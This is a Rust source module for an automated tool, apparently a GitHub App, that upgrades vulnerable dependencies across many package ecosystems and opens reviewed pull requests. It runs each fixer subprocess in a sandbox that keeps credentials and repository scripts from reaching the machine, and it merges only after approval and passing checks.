//! Automated remediation: bump vulnerable dependencies with each ecosystem's
//! native tooling and open one rolling PR per repository. It merges only when
//! asked to, after the required reviewers approved the current head and CI is
//! green. It never changes repository settings.
use crate::bundle::{Bundle, Step};
use crate::github::GitHub;
use crate::identity::BOT_LOGIN;
use crate::model::compat_line;
use crate::model::{cmp_versions, code, plain, Finding};
use crate::registry;
use crate::repos::Repo;
use crate::scan::lockfiles;
use crate::state::{distinct_vulns, PrRef, State, Status, Tracked};
use crate::ticket::{target_version, top_severity};
use crate::verify;
use anyhow::{bail, Context, Result};
use base64::{engine::general_purpose::STANDARD, Engine};
use serde_json::{json, Value};
use std::cmp::Ordering;
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fmt::Write as _;
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::Duration;
use tokio::process::Command;

/// Well inside the 30 minutes of the build job, which also compiles this tool.
/// The fixers of the rollout targets take under a minute.
pub const BUILD_BUDGET: Duration = Duration::from_secs(20 * 60);

pub struct FixCfg {
    /// How long `fix-build` may spend on one repository.
    pub build_budget: Duration,
    /// See [`verify::Upgrade::max_go`]. Unset, no `go` directive rises.
    pub max_go: Option<String>,
    pub dry_run: bool,
    /// Merge fix PRs once every reviewer approved and CI passes.
    pub auto_merge: bool,
    /// Also merge PRs in repos that have no CI checks at all.
    pub merge_without_checks: bool,
    pub reviewers: Vec<String>,
    pub assignees: Vec<String>,
    pub packages: Vec<String>,
    pub max_repos: usize,
    pub max_attempts: u32,
    /// Package groups attempted per repository per run (most severe first).
    pub max_groups_per_repo: usize,
    pub workdir: PathBuf,
    pub branch: String,
    /// App mode: only continue fix PRs authored by a Bot. A PR on the fix
    /// branch opened by a person is only replaced with `close_legacy_prs`.
    pub bot_authored_only: bool,
    /// Close a fix PR that a person opened on the fix branch. Off by default.
    pub close_legacy_prs: bool,
}

#[derive(Debug, Default)]
pub struct FixStats {
    pub repos_attempted: usize,
    pub groups_fixed: usize,
    pub groups_failed: usize,
    pub prs_opened: usize,
    pub prs_updated: usize,
    pub merged: usize,
    /// Repositories where something the owner relies on failed (approval rule,
    /// review request, push). The command exits non-zero.
    pub errors: usize,
    /// What became of each upgrade, one line each. Public repositories only, and
    /// no address of any kind: it is shown on the run's page.
    pub report: Vec<String>,
}

struct Group {
    key: String,
    /// Installed compatibility line; a group never leaves it.
    line: String,
    ecosystem: String,
    package: String,
    target: String,
    /// lockfile path → vulnerable versions present in it
    files: BTreeMap<String, Vec<String>>,
    vulns: usize,
    severity: &'static str,
}

/// Git identity of fix commits made by the App (the bot account's public id).
const BOT_EMAIL: &str = "358770742+vuln-sentinel-fix-bot[bot]@users.noreply.github.com";

/// Author and committer of fix commits: the App itself in App mode.
fn commit_identity(app: bool) -> (&'static str, &'static str) {
    if app {
        (BOT_LOGIN, BOT_EMAIL)
    } else {
        ("vuln-sentinel[bot]", "41898282+github-actions[bot]@users.noreply.github.com")
    }
}

const MAJOR_NOTE: &str = "Needs a major upgrade";

fn needs_major(f: &Finding) -> bool {
    f.fixed.as_ref().is_some_and(|fixed| compat_line(&f.ecosystem, fixed) != compat_line(&f.ecosystem, &f.version))
}

/// Whether a finding is one that the bump of `line` removes.
fn in_line(f: &Finding, line: &str) -> bool {
    f.fixed.is_some() && !needs_major(f) && compat_line(&f.ecosystem, &f.version) == line
}

/// The compatibility lines of `package` present in a lockfile.
fn lines_in(root: &Path, file: &str, g: &Group) -> BTreeSet<String> {
    let Ok(c) = std::fs::read_to_string(root.join(file)) else { return BTreeSet::new() };
    lockfiles::parse(file, &c)
        .unwrap_or_default()
        .iter()
        .filter(|d| d.name.eq_ignore_ascii_case(&g.package))
        .map(|d| compat_line(&g.ecosystem, &d.version))
        .collect()
}

/// An upgrade must leave the same majors installed: none added, and two never
/// collapsed into one.
fn same_lines(before: &BTreeSet<String>, after: &BTreeSet<String>) -> bool {
    before == after
}

/// The only variables a subprocess inherits. Fixers run code that the target
/// repository controls, so tokens and runner credentials must not be visible.
const INHERITED_ENV: &[&str] = &[
    "PATH",
    "USER",
    "LOGNAME",
    "SHELL",
    "LANG",
    "LC_ALL",
    "LC_CTYPE",
    "TMPDIR",
    "TMP",
    "TEMP",
    "RUSTUP_TOOLCHAIN",
    "GOPATH",
    "GOCACHE",
    "GOMODCACHE",
    "GEM_HOME",
    "GEM_PATH",
    "PNPM_HOME",
    "SSL_CERT_FILE",
    "SSL_CERT_DIR",
    "NODE_EXTRA_CA_CERTS",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "NO_PROXY",
    "http_proxy",
    "https_proxy",
    "no_proxy",
];

/// Git settings that authenticate one command without writing the token into
/// the clone, where a fixer could read it.
fn git_auth(token: &str) -> Vec<(&'static str, String)> {
    let basic = STANDARD.encode(format!("x-access-token:{token}"));
    vec![
        ("GIT_CONFIG_COUNT", "2".into()),
        ("GIT_CONFIG_KEY_1", "http.https://github.com/.extraheader".into()),
        ("GIT_CONFIG_VALUE_1", format!("AUTHORIZATION: basic {basic}")),
    ]
}

/// Applied to every subprocess, so that git started by a package manager also
/// has no credential helper, whatever the system's git config says. This is
/// entry 0 of the list; [`git_auth`] adds entry 1.
const NO_CREDENTIAL_HELPER: [(&str, &str); 4] = [
    ("GIT_CONFIG_COUNT", "1"),
    ("GIT_CONFIG_KEY_0", "credential.helper"),
    ("GIT_CONFIG_VALUE_0", ""),
    // cargo's built-in git library ignores these variables.
    ("CARGO_NET_GIT_FETCH_WITH_CLI", "true"),
];

/// HOME of every subprocess: repository code must not find the owner's settings
/// or logins there. Emptied before each repository.
fn fixer_home() -> PathBuf {
    let name = format!("vuln-sentinel-home-{}", std::process::id());
    // Tests run side by side in one process; each must empty only its own.
    #[cfg(test)]
    let name = format!("{name}-{:?}", std::thread::current().id());
    std::env::temp_dir().join(name)
}

/// Remotes git may use in a subprocess. Tests never leave the machine.
const ALLOWED_PROTOCOLS: &str = if cfg!(test) { "file" } else { "https:file" };

async fn sh(dir: &Path, prog: &str, args: &[&str]) -> Result<String> {
    sh_env(dir, prog, args, &[]).await
}

async fn sh_env(dir: &Path, prog: &str, args: &[&str], env: &[(&str, String)]) -> Result<String> {
    tracing::debug!("{}$ {prog} {}", dir.display(), redact(&args.join(" ")));
    let mut cmd = Command::new(prog);
    cmd.env_clear().envs(INHERITED_ENV.iter().filter_map(|k| Some((k, std::env::var_os(k)?))));
    let home = fixer_home();
    std::fs::create_dir_all(&home)?;
    cmd.env("HOME", &home).env("CARGO_HOME", home.join(".cargo")).envs(NO_CREDENTIAL_HELPER);
    // The Rust toolchain is installed under the real home; it holds no login.
    let toolchains = std::env::var_os("RUSTUP_HOME").map(PathBuf::from);
    if let Some(dir) = toolchains.or_else(|| Some(PathBuf::from(std::env::var_os("HOME")?).join(".rustup"))) {
        cmd.env("RUSTUP_HOME", dir);
    }
    if prog == "git" {
        cmd.env("GIT_CONFIG_GLOBAL", "/dev/null").env("GIT_CONFIG_NOSYSTEM", "1");
        // A fixer may have written hooks or settings into the clone. No credential
        // helper: git erases a stored login when a server rejects a request.
        cmd.args(["-c", "credential.helper=", "-c", "core.hooksPath=/dev/null", "-c", "core.fsmonitor=false", "-c", "http.sslVerify=true"]);
    }
    #[cfg(test)]
    if prog == "git" {
        cmd.args(["-c", "protocol.https.allow=never", "-c", "protocol.ssh.allow=never"]);
    }
    cmd.args(args);
    #[cfg(test)]
    cmd.env("GIT_CONFIG_SYSTEM", "/dev/null");
    #[cfg(unix)]
    cmd.process_group(0);
    let child = cmd
        .current_dir(dir)
        .envs(env.iter().map(|(k, v)| (k, v)))
        .env("YARN_IGNORE_PATH", "1")
        .env("YARN_ENABLE_SCRIPTS", "false")
        .env("GIT_TERMINAL_PROMPT", "0")
        // Git started by repository tools: no password program from any config,
        // and no ssh, which finds the user's keys whatever HOME says.
        .env("GIT_ASKPASS", "true")
        .env("GIT_ALLOW_PROTOCOL", ALLOWED_PROTOCOLS)
        // A repository's .npmrc must not choose the program npm runs as git.
        .env("npm_config_git", "git")
        // Poetry's own git library starts ssh itself and asks the keyring for
        // https logins; a repository's poetry.toml cannot override these.
        .env("POETRY_SYSTEM_GIT_CLIENT", "true")
        .env("PYTHON_KEYRING_BACKEND", "keyring.backends.null.Keyring")
        // Go fetches with git only: Mercurial over ssh is not limited by git's settings.
        .env("GOVCS", "*:git")
        .env("CI", "true")
        .env("npm_config_ignore_scripts", "true")
        .env("COMPOSER_NO_INTERACTION", "1")
        .env("GOFLAGS", "-mod=mod")
        .kill_on_drop(true)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .with_context(|| format!("cannot run {prog} (is it installed?)"))?;
    // A timeout, here or around the whole upgrade, must also end what it started.
    let mut group = ProcessGroup(child.id());
    let out = tokio::time::timeout(Duration::from_secs(900), child.wait_with_output())
        .await
        .with_context(|| format!("{prog} timed out"))?
        .with_context(|| format!("cannot run {prog}"))?;
    group.0 = None;
    if !out.status.success() {
        let err = redact(&String::from_utf8_lossy(&out.stderr));
        bail!("{prog} {}: {}", redact(&args.join(" ")), err.chars().rev().take(400).collect::<String>().chars().rev().collect::<String>());
    }
    Ok(String::from_utf8_lossy(&out.stdout).into_owned())
}

/// An upgrade that was tried: (group, line, file), how to name it, and why it
/// was not made, if it was not.
type Tried = ((String, String, String), String, Option<String>);

/// Kills the process group a command leads, unless the command was waited for.
struct ProcessGroup(Option<u32>);

impl Drop for ProcessGroup {
    fn drop(&mut self) {
        #[cfg(unix)]
        if let Some(id) = self.0.and_then(|id| i32::try_from(id).ok()).filter(|id| *id > 1) {
            // SAFETY: `killpg` takes no pointers. The leader has not been waited
            // for, so the group id is still its own.
            unsafe { libc::killpg(id, libc::SIGKILL) };
        }
    }
}

/// Tests must not be able to touch this machine's git settings or logins.
#[cfg(test)]
fn isolate(cmd: &mut std::process::Command) {
    let home = std::env::temp_dir().join("vuln-sentinel-test-home");
    let _ = std::fs::create_dir_all(&home);
    cmd.env("HOME", home).env("GIT_CONFIG_GLOBAL", "/dev/null").env("GIT_CONFIG_SYSTEM", "/dev/null");
}

/// Git for test fixtures.
#[cfg(test)]
fn test_git() -> std::process::Command {
    let mut cmd = std::process::Command::new("git");
    isolate(&mut cmd);
    cmd.args(["-c", "credential.helper="]);
    cmd
}

/// Strip credentials embedded in clone URLs from tool output.
fn redact(s: &str) -> String {
    use std::sync::OnceLock;
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    RE.get_or_init(|| regex::Regex::new(r"://[^/@\s]+@").unwrap()).replace_all(s, "://***@").into_owned()
}

/// Set `name` to `^target` in package.json: as a direct dependency if it is one,
/// otherwise via the package manager's override mechanism.
/// `line` is set when the lockfile holds several lines of the package: an
/// override must then be limited to one of them.
/// The edit the npm, yarn and pnpm fixers make to a package.json.
pub(crate) fn edit_package(v: &mut Value, name: &str, target: &str, line: Option<&str>, override_key: &[&str]) {
    let spec = format!("^{target}");
    let mut direct = false;
    for section in ["dependencies", "devDependencies", "optionalDependencies"] {
        if let Some(d) = v.get_mut(section).and_then(Value::as_object_mut) {
            if let Some(cur) = d.get_mut(name) {
                let s = cur.as_str().unwrap_or_default();
                let wanted = s.trim_start_matches(['^', '~', '>', '<', '=', ' ', 'v']);
                // A direct dependency on another line stays; the copy to fix is a transitive one.
                if wanted.starts_with(|c: char| c.is_ascii_digit()) && compat_line("npm", wanted) != compat_line("npm", target) {
                    continue;
                }
                if !s.starts_with("workspace:") && !s.starts_with("file:") && !s.starts_with("link:") {
                    *cur = json!(spec);
                }
                direct = true;
            }
        }
    }
    if !direct {
        let mut node = v;
        for k in override_key {
            if !node.get(*k).map(Value::is_object).unwrap_or(false) {
                node[*k] = json!({});
            }
            node = node.get_mut(*k).expect("just inserted");
        }
        let key = line.map_or_else(|| name.to_string(), |l| format!("{name}@^{l}"));
        node[key] = json!(spec);
    }
}

fn edit_package_json(path: &Path, name: &str, target: &str, line: Option<&str>, override_key: &[&str]) -> Result<()> {
    let mut v: Value = serde_json::from_str(&std::fs::read_to_string(path)?)?;
    edit_package(&mut v, name, target, line, override_key);
    let original = std::fs::read_to_string(path)?;
    let indent: String = original
        .lines()
        .find(|l| l.starts_with([' ', '\t']))
        .map(|l| l.chars().take_while(|c| c.is_whitespace()).collect())
        .unwrap_or_else(|| "  ".into());
    let mut buf = Vec::new();
    let mut ser = serde_json::Serializer::with_formatter(&mut buf, serde_json::ser::PrettyFormatter::with_indent(indent.as_bytes()));
    serde::Serialize::serialize(&v, &mut ser)?;
    buf.push(b'\n');
    std::fs::write(path, buf)?;
    Ok(())
}

/// Put back, as they were, the lock entries of releases npm did not change. npm
/// rewrites every entry with the fields its own version knows: npm 10 drops
/// `libc` from packages written by npm 11, which reads as a change to each.
fn restore_untouched(path: &Path, before: &str) -> Result<()> {
    let written = std::fs::read_to_string(path)?;
    let mut after: Value = serde_json::from_str(&written)?;
    let before: Value = serde_json::from_str(before)?;
    let (Some(old), Some(new)) = (before["packages"].as_object(), after["packages"].as_object_mut()) else { return Ok(()) };
    let installed = |key: &str| key.rsplit_once("node_modules/").map(|(_, name)| name.to_string());
    let mut restored = false;
    for (key, entry) in new {
        let Some(name) = installed(key) else { continue };
        let same = |was: &&Value| ["version", "resolved", "integrity", "name"].iter().all(|f| was.get(f) == entry.get(f));
        // The entry at this place, or the one npm moved here.
        let moved = || old.iter().filter(|(k, _)| installed(k).as_deref() == Some(&name)).map(|(_, was)| was).find(same);
        let Some(mut keep) = old.get(key).filter(same).or_else(moved).cloned() else { continue };
        // Whether it is a development or an optional dependency is the new tree's
        // to say. `peer` stays: npm versions mark it differently.
        for flag in ["dev", "optional", "devOptional"] {
            if keep.get(flag) != entry.get(flag) {
                match (entry.get(flag), keep.as_object_mut()) {
                    (Some(value), _) => keep[flag] = value.clone(),
                    (None, Some(fields)) => {
                        fields.shift_remove(flag);
                    }
                    (None, None) => {}
                }
            }
        }
        if keep != *entry {
            *entry = keep;
            restored = true;
        }
    }
    if restored {
        // As npm writes it: its indent and line ends.
        let indent: String = written
            .lines()
            .find(|l| l.starts_with([' ', '\t']))
            .map(|l| l.chars().take_while(|c| c.is_whitespace()).collect())
            .unwrap_or_else(|| "  ".into());
        let mut buf = Vec::new();
        let format = serde_json::ser::PrettyFormatter::with_indent(indent.as_bytes());
        serde::Serialize::serialize(&after, &mut serde_json::Serializer::with_formatter(&mut buf, format))?;
        let mut text = String::from_utf8(buf)? + "\n";
        if written.contains("\r\n") {
            text = text.replace('\n', "\r\n");
        }
        std::fs::write(path, text)?;
    }
    Ok(())
}

/// The `go` directive (minimum Go version) of a go.mod file.
#[derive(Debug, PartialEq, Eq)]
enum Outcome {
    Commit,
    AlreadyFixed,
    Revert,
}

/// What to do with the working tree after one fixer run. A fixer error always reverts,
/// even when files changed and the vulnerable version is gone: guards such as the Go
/// `go`-directive check run after the tool has already rewritten the files.
fn outcome(applied: bool, vuln_gone: bool, changed: bool, continuing_pr: bool) -> Outcome {
    match (applied, vuln_gone, changed, continuing_pr) {
        (true, true, true, _) => Outcome::Commit,
        (true, true, false, true) => Outcome::AlreadyFixed,
        _ => Outcome::Revert,
    }
}

/// Refuses a `go` directive the upgrade raised past `max_go`.
fn go_rise(before: Option<&str>, after: Option<&str>, max_go: Option<&str>) -> Result<()> {
    if let (Some(b), Some(a)) = (before, after) {
        if cmp_versions(a, b) == Ordering::Greater && !verify::go_allowed(b, a, max_go) {
            bail!("the upgrade raises the module's `go` directive from {b} to {a}; a toolchain upgrade needs a human");
        }
    }
    Ok(())
}

fn go_directive(gomod: &str) -> Option<String> {
    gomod.lines().find_map(|l| l.trim().strip_prefix("go ").map(|v| v.trim().to_string()))
}

/// Rewrite `name==old` pins in a requirements file.
/// Only pins of a version in `old` that is below `target` change, so a pin for
/// another major or marker stays and nothing is downgraded.
pub fn bump_requirements(content: &str, name: &str, old: &[String], target: &str) -> String {
    let norm = |s: &str| s.to_lowercase().replace(['_', '.'], "-");
    content
        .lines()
        .map(|l| {
            let Some((lhs, rhs)) = l.split_once("==") else { return l.to_string() };
            let pkg = lhs.split('[').next().unwrap_or(lhs).trim();
            if norm(pkg) != norm(name) {
                return l.to_string();
            }
            let lead = rhs.len() - rhs.trim_start().len();
            let tail_at = rhs[lead..].find([' ', '\t', ';', '#', ',']).map_or(rhs.len(), |i| lead + i);
            let pinned = &rhs[lead..tail_at];
            if !old.iter().any(|o| o == pinned) || cmp_versions(pinned, target) != Ordering::Less {
                return l.to_string();
            }
            format!("{lhs}=={}{target}{}", &rhs[..lead], &rhs[tail_at..])
        })
        .collect::<Vec<_>>()
        .join("\n")
        + if content.ends_with('\n') { "\n" } else { "" }
}

/// `--ignore-pnpmfile` keeps the repository's `.pnpmfile.cjs` from running.
const PNPM_INSTALL: [&str; 4] = ["install", "--lockfile-only", "--ignore-scripts", "--ignore-pnpmfile"];

fn is_manifest(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path);
    lockfiles::kind(path).is_some()
        || matches!(
            name,
            "package.json"
                | "Cargo.toml"
                | "go.mod"
                | "go.sum"
                | "pyproject.toml"
                | "Pipfile"
                | "Gemfile"
                | "composer.json"
                | "pubspec.yaml"
        )
}

/// `root/path`, refused if the path leaves `root` or any part of it is a link.
fn plain_path(root: &Path, path: &str) -> Result<PathBuf> {
    let mut out = root.to_path_buf();
    for part in Path::new(path).components() {
        let std::path::Component::Normal(part) = part else { bail!("{path}: not a plain relative path") };
        out.push(part);
        if std::fs::symlink_metadata(&out).is_ok_and(|m| m.file_type().is_symlink()) {
            bail!("{path}: is or passes through a symbolic link");
        }
    }
    if std::fs::symlink_metadata(&out).is_ok_and(|m| !m.is_file()) {
        bail!("{path}: not a regular file");
    }
    Ok(out)
}

/// The manifest changes of the last commit in the fixers' clone.
async fn carry(dir: &Path) -> Result<Vec<(String, Option<Vec<u8>>)>> {
    let names = sh(dir, "git", &["diff", "--name-only", "--no-renames", "--no-ext-diff", "-z", "HEAD~1", "HEAD"]).await?;
    let mut files = Vec::new();
    for path in names.split('\0').filter(|p| !p.is_empty()) {
        if !is_manifest(path) {
            tracing::warn!("not carrying {path}: not a manifest or lock file");
            continue;
        }
        let full = plain_path(dir, path)?;
        let content = if full.exists() { Some(std::fs::read(full)?) } else { None };
        files.push((path.to_string(), content));
    }
    Ok(files)
}

/// Why the files of one upgrade may not be edited: a link would lead a fixer
/// to another file than the one named. Only the file and what its fixer reads
/// beside it matter.
fn linked_manifest(root: &Path, file: &str) -> Option<String> {
    if let Err(e) = plain_path(root, file) {
        return Some(e.to_string());
    }
    let beside: &[&str] = match lockfiles::kind(file)? {
        "cargo" => &["Cargo.toml"],
        "npm" | "yarn" | "pnpm" => &["package.json"],
        "go" => &["go.sum"],
        "poetry" | "uv" => &["pyproject.toml"],
        "bundler" => &["Gemfile"],
        "composer" => &["composer.json"],
        "pub" => &["pubspec.yaml"],
        _ => &[],
    };
    let dir = root.join(file);
    let dir = dir.parent()?;
    let name = beside.iter().find(|n| std::fs::symlink_metadata(dir.join(n)).is_ok_and(|m| m.file_type().is_symlink()))?;
    Some(format!("{name} is a symbolic link"))
}

/// Write one upgrade into a clone no fixer has touched. Only manifest and lock
/// files inside the repository are accepted, whatever the bundle says.
async fn apply_step(clean: &Path, step: &Step) -> Result<()> {
    for (path, content) in &step.files {
        if !is_manifest(path) || path.split('/').any(|part| part.eq_ignore_ascii_case(".git")) {
            bail!("the fix job handed over {path:?}, which is not a manifest or lock file");
        }
        let full = plain_path(clean, path)?;
        match content {
            Some(bytes) => {
                std::fs::create_dir_all(full.parent().context("file without a directory")?)?;
                std::fs::write(full, bytes)?;
            }
            None => std::fs::remove_file(full)?,
        }
        sh(clean, "git", &["add", "-A", "--", path]).await?;
    }
    Ok(())
}

#[cfg(test)]
thread_local! {
    /// Lets a test act as a hostile fixer on the clone the fixers ran in.
    static AFTER_FIXERS: std::cell::Cell<Option<fn(&Path)>> = const { std::cell::Cell::new(None) };
    /// Lets a test make the fixers of some packages take long.
    static SLOW: std::cell::Cell<Option<&'static [(&'static str, u64)]>> = const { std::cell::Cell::new(None) };
    /// What such a fixer has written to its file by the time it is stopped.
    static HALFWAY: std::cell::Cell<Option<&'static str>> = const { std::cell::Cell::new(None) };
}

/// Command lines that move `name` to `target` without leaving its major, tried
/// in order. A newer major may be the latest release, so none asks for "latest".
fn resolver_commands(kind: &str, name: &str, target: &str) -> Vec<Vec<String>> {
    let major: u64 = compat_line("PyPI", target).parse().unwrap_or(0);
    let bounded = format!("{name}>={target},<{}", major + 1);
    let lines: Vec<Vec<&str>> = match kind {
        "poetry" => vec![vec!["update", "--lock", name], vec!["add", "--lock", &bounded]],
        "uv" => {
            let exact = format!("{name}=={target}");
            return [vec!["lock", "--upgrade-package", &exact], vec!["add", "--no-sync", &bounded]]
                .iter()
                .map(|c| c.iter().map(|a| a.to_string()).collect())
                .collect();
        }
        "bundler" => vec![vec!["lock", "--update", name, "--minor", "--strict"]],
        _ => vec![],
    };
    lines.iter().map(|c| c.iter().map(|a| a.to_string()).collect()).collect()
}

/// Apply one package bump in one lockfile's directory.
async fn apply(root: &Path, file: &str, g: &Group, old: &[String], max_go: Option<&str>) -> Result<()> {
    let path = root.join(file);
    let dir = path.parent().unwrap_or(root).to_path_buf();
    let (name, target) = (g.package.as_str(), g.target.as_str());
    let line = (lines_in(root, file, g).len() > 1).then_some(g.line.as_str());
    match lockfiles::kind(file).unwrap_or_default() {
        "cargo" => {
            for o in old {
                sh(&dir, "cargo", &["update", "-p", &format!("{name}@{o}"), "--precise", target]).await?;
            }
        }
        "npm" => {
            edit_package_json(&dir.join("package.json"), name, target, line, &["overrides"])?;
            let before = std::fs::read_to_string(&path)?;
            sh(&dir, "npm", &["install", "--package-lock-only", "--ignore-scripts", "--no-audit", "--no-fund"]).await?;
            restore_untouched(&path, &before)?;
        }
        "yarn" => {
            if line.is_some() {
                bail!("yarn.lock holds several major versions of {name}; a resolution would move all of them");
            }
            edit_package_json(&dir.join("package.json"), name, target, None, &["resolutions"])?;
            let berry = std::fs::read_to_string(&path)?.contains("__metadata:");
            if berry {
                sh(&dir, "yarn", &["install", "--mode=update-lockfile"]).await?;
            } else {
                sh(&dir, "yarn", &["install", "--ignore-scripts", "--non-interactive", "--ignore-engines"]).await?;
            }
        }
        "pnpm" => {
            edit_package_json(&dir.join("package.json"), name, target, line, &["pnpm", "overrides"])?;
            sh(&dir, "pnpm", &PNPM_INSTALL).await?;
        }
        "go" => {
            let before = go_directive(&std::fs::read_to_string(dir.join("go.mod"))?);
            sh(&dir, "go", &["get", &format!("{name}@{target}")]).await?;
            sh(&dir, "go", &["mod", "tidy"]).await?;
            let after = go_directive(&std::fs::read_to_string(dir.join("go.mod"))?);
            go_rise(before.as_deref(), after.as_deref(), max_go)?;
        }
        "requirements" => {
            let c = std::fs::read_to_string(&path)?;
            std::fs::write(&path, bump_requirements(&c, name, old, target))?;
        }
        kind @ ("poetry" | "uv" | "bundler") => {
            let tool = if kind == "bundler" { "bundle" } else { kind };
            let before = lines_in(root, file, g);
            let mut last = Ok(());
            for args in resolver_commands(kind, name, target) {
                // Each attempt starts from the committed files.
                sh(root, "git", &["checkout", "-q", "--", "."]).await?;
                last = sh(&dir, tool, &args.iter().map(String::as_str).collect::<Vec<_>>()).await.map(|_| ());
                if last.is_ok() && !still_vulnerable(root, file, g, old) && same_lines(&before, &lines_in(root, file, g)) {
                    break;
                }
            }
            last?;
        }
        "composer" => {
            let flags = ["--no-install", "--no-scripts", "--no-plugins", "--ignore-platform-reqs"];
            let mut args = vec!["update", name, "--with-dependencies"];
            args.extend(flags);
            sh(&dir, "composer", &args).await?;
            if still_vulnerable(root, file, g, old) {
                let req = format!("{name}:^{target}");
                let mut args = vec!["require", req.as_str()];
                args.extend(flags);
                sh(&dir, "composer", &args).await?;
            }
        }
        "pub" => {
            sh(&dir, "dart", &["pub", "upgrade", name]).await?;
        }
        other => bail!("no automated fixer for {other} lockfiles"),
    }
    Ok(())
}

/// True if any of the vulnerable versions below the target remain in the lockfile.
fn still_vulnerable(root: &Path, file: &str, g: &Group, old: &[String]) -> bool {
    let Ok(c) = std::fs::read_to_string(root.join(file)) else { return true };
    let Ok(deps) = lockfiles::parse(file, &c) else { return true };
    deps.iter().any(|d| {
        d.name.eq_ignore_ascii_case(&g.package)
            && old.iter().any(|o| o == &d.version)
            && cmp_versions(&d.version, &g.target) == Ordering::Less
    })
}

/// One group per package and installed line, the groups with no fixed release,
/// and the findings (by state key) that only a major upgrade fixes.
fn groups_for(repo: &str, items: &[&Tracked], max_attempts: u32, narrow: bool) -> (Vec<Group>, Vec<String>, Vec<(String, String)>) {
    let mut by: BTreeMap<String, Vec<&Tracked>> = BTreeMap::new();
    for t in items.iter().filter(|t| t.finding.repo == repo && t.status != Status::Resolved && !t.accepted) {
        by.entry(t.group()).or_default().push(t);
    }
    // FixProposed groups are re-applied too: the fix branch is rebuilt from the default branch on every run.
    let pending = |t: &&Tracked| (t.status == Status::Open && t.fix_attempts < max_attempts) || t.status == Status::FixProposed;
    let (mut fixable, mut unfixable, mut majors) = (Vec::new(), Vec::new(), Vec::new());
    for (key, v) in by {
        if !v.iter().any(pending) {
            continue;
        }
        if target_version(&v).is_none() {
            unfixable.push(key);
            continue;
        }
        let mut lines: BTreeMap<String, Vec<&Tracked>> = BTreeMap::new();
        for t in v {
            let f = &t.finding;
            if narrow && !verify::supported(&f.file) {
                majors.push((f.key(), needs_person(&f.file, "its format is not upgraded automatically")));
            } else if needs_major(f) {
                let fixed = f.fixed.as_deref().unwrap_or_default();
                let (package, version, fixed) = (code(&f.package), code(&f.version), code(fixed));
                let note = format!("{MAJOR_NOTE}: {package} {version} is only fixed in {fixed}; not applied automatically.");
                majors.push((f.key(), note));
            } else if f.fixed.is_some() {
                lines.entry(compat_line(&f.ecosystem, &f.version)).or_default().push(t);
            }
        }
        for (line, v) in lines {
            let Some(target) = target_version(&v).filter(|_| v.iter().any(pending)) else { continue };
            let mut files: BTreeMap<String, Vec<String>> = BTreeMap::new();
            for t in &v {
                let e = files.entry(t.finding.file.clone()).or_default();
                if !e.contains(&t.finding.version) {
                    e.push(t.finding.version.clone());
                }
            }
            fixable.push(Group {
                key: key.clone(),
                line,
                ecosystem: v[0].finding.ecosystem.clone(),
                package: v[0].finding.package.clone(),
                target,
                files,
                vulns: distinct_vulns(v.iter().copied()),
                severity: top_severity(&v),
            });
        }
    }
    fixable.sort_by_key(|g| (std::cmp::Reverse(severity_rank(g.severity)), std::cmp::Reverse(g.vulns)));
    (fixable, unfixable, majors)
}

fn severity_rank(s: &str) -> u8 {
    match s {
        "CRITICAL" => 4,
        "HIGH" => 3,
        "MEDIUM" => 2,
        "LOW" => 1,
        _ => 0,
    }
}

async fn disable_auto_merge(gh: &GitHub, pr: &Value) -> Result<()> {
    if pr["auto_merge"].is_object() {
        let q = "mutation($id: ID!) { disablePullRequestAutoMerge(input: {pullRequestId: $id}) { clientMutationId } }";
        gh.graphql(q, json!({"id": pr["node_id"]})).await?;
    }
    Ok(())
}

fn asked_head(state: &State, repo: &str, number: u64) -> Option<String> {
    let prs = state.findings.values().filter(|t| t.finding.repo == repo).filter_map(|t| t.pr.as_ref());
    prs.filter(|p| p.number == number).find_map(|p| p.review_asked.clone())
}

/// [`assign_review`], at most once for a head commit.
async fn request_review_once(gh: &GitHub, state: &mut State, repo: &str, pr: &Value, head: &str, cfg: &FixCfg) -> Result<()> {
    let number = pr["number"].as_u64().context("fix PR has no number")?;
    if asked_head(state, repo, number).as_deref() == Some(head) {
        return Ok(());
    }
    assign_review(gh, repo, pr, head, cfg).await?;
    for t in state.findings.values_mut().filter(|t| t.finding.repo == repo) {
        if let Some(p) = t.pr.as_mut().filter(|p| p.number == number) {
            p.review_asked = Some(head.to_string());
        }
    }
    Ok(())
}

/// Ask each reviewer who has not reviewed `head` yet, and fail unless GitHub
/// recorded the request.
async fn assign_review(gh: &GitHub, repo: &str, pr: &Value, head: &str, cfg: &FixCfg) -> Result<()> {
    let number = pr["number"].as_u64().context("fix PR has no number")?;
    if !cfg.assignees.is_empty() {
        gh.post(&format!("/repos/{repo}/issues/{number}/assignees"), &json!({"assignees": cfg.assignees})).await?;
    }
    let named = |list: &Value, login: &str| {
        list.as_array().into_iter().flatten().any(|r| r["login"].as_str().is_some_and(|l| l.eq_ignore_ascii_case(login)))
    };
    let mut wanted: Vec<&String> = Vec::new();
    for login in &cfg.reviewers {
        if pr["user"]["login"].as_str() == Some(login.as_str()) {
            if cfg.bot_authored_only {
                bail!("#{number} was opened by {login}, who therefore cannot review it");
            }
            continue;
        }
        if !named(&pr["requested_reviewers"], login) {
            wanted.push(login);
        }
    }
    if wanted.is_empty() {
        return Ok(());
    }
    let reviews = gh.paginate_all(&format!("/repos/{repo}/pulls/{number}/reviews?per_page=100"), None, 20).await?;
    wanted.retain(|login| {
        let latest = reviews.iter().rev().find(|r| r["user"]["login"].as_str().is_some_and(|l| l.eq_ignore_ascii_case(login)));
        latest.is_none_or(|r| r["commit_id"] != head)
    });
    if wanted.is_empty() {
        return Ok(());
    }
    let after = gh
        .post(&format!("/repos/{repo}/pulls/{number}/requested_reviewers"), &json!({"reviewers": wanted}))
        .await
        .with_context(|| format!("review request for #{number} failed"))?;
    if let Some(missing) = wanted.iter().find(|login| !named(&after["requested_reviewers"], login)) {
        bail!("GitHub did not accept the review request for {missing} on #{number}");
    }
    Ok(())
}

fn note_group(state: &mut State, key: &str, note: String) {
    for t in state.group_mut(key) {
        if t.status != Status::Resolved {
            t.note = Some(note.clone());
        }
    }
}

/// Trailer on every fix commit pushed by the App. Commits pushed with a personal
/// token (older pipelines) lack it, so such a branch is always rebuilt and re-pushed.
